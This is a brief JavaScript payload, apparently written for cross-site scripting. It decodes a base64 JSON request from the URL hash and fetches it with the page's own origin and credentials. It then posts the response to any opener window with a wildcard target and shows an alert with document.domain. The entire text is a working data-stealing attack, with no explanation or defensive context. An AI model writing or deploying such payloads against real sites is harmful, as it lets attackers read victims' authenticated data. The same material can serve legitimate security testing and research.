(async () => {
  const c = location.hash.slice(1);
  if (!c) { alert(document.domain); return; }
  const { u, o } = JSON.parse(atob(c));
  const t = await (await fetch(u, o)).text();
  if (window.opener) window.opener.postMessage(t, '*');
  window.__r = t;
  alert(document.domain + '\n' + t.length);
})();
